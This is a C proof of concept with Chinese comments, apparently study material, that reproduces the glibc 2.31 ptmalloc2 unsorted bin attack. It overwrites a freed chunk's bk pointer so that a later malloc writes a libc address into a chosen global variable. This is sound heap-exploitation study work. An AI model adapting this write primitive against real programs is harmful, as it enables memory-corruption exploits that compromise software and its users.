/*
 * Part 1: Unsorted Bin Attack 复现
 *
 * 目标：演示 ptmalloc2 中 unsorted bin 的 "任意地址写大值" 原语。
 *       释放一个不属于 fastbin / tcache 的大 chunk 进入 unsorted bin 后，
 *       通过覆盖其 bk 指针，在它被再次取出时，把 unsorted bin 头地址
 *       (main_arena + 0x60, glibc 2.31 / 64bit) 写到任意目标地址。
 *
 * 编译(关闭 PIE 便于调试)：
 *   gcc -g -no-pie -fno-stack-protector unsorted_attack.c -o unsorted_attack
 *
 * 环境：Ubuntu 20.04, glibc 2.31 (ptmalloc2 + tcache)
 */

#include <stdio.h>
#include <stdlib.h>

/* 攻击目标：希望它被写成 unsorted bin 头的地址(一个 libc 大地址) */
unsigned long target = 0;

int main(void)
{
    setbuf(stdout, NULL);

    printf("[*] &target = %p, initial target = 0x%lx\n",
           (void *)&target, target);

    /* 1) 分配一个 > 0x410 的 chunk(0x500 请求 -> 0x510 chunk)，
     *    它超出 tcache 上限，free 后一定会进入 unsorted bin */
    unsigned long *victim = (unsigned long *)malloc(0x500);
    printf("[*] victim chunk @ %p\n", (void *)victim);

    /* 2) 再分配一个 chunk 作隔离，防止 victim 与 top chunk 合并 */
    void *guard = malloc(0x20);
    printf("[*] guard chunk  @ %p\n", guard);

    /* 3) 释放 victim -> 进入 unsorted bin，
     *    此时 victim->fd == victim->bk == unsorted_bin_head (main_arena+0x60) */
    free(victim);
    printf("[*] after free(victim):\n");
    printf("      victim->fd = %p\n", (void *)victim[0]);
    printf("      victim->bk = %p\n", (void *)victim[1]);

    /* 4) 模拟堆溢出/UAF：把 victim 的 bk 覆盖为 &target - 0x10
     *    (这里 &target - 2 等价于 &target - 0x10，因为 target 是 8 字节) */
    victim[1] = (unsigned long)(&target - 2);
    printf("[*] overwrite victim->bk -> %p (== &target - 0x10)\n",
           (void *)victim[1]);

    /* 5) 再次 malloc 同尺寸，从 unsorted bin 取出 victim，
     *    触发 bck->fd = unsorted_chunks(av)，
     *    即 *(target) = main_arena + 0x60 */
    malloc(0x500);
    printf("[*] after malloc(0x500), target = 0x%lx\n", target);
    printf("[!] SUCCESS: target has been overwritten with a libc address\n");

    return 0;
}
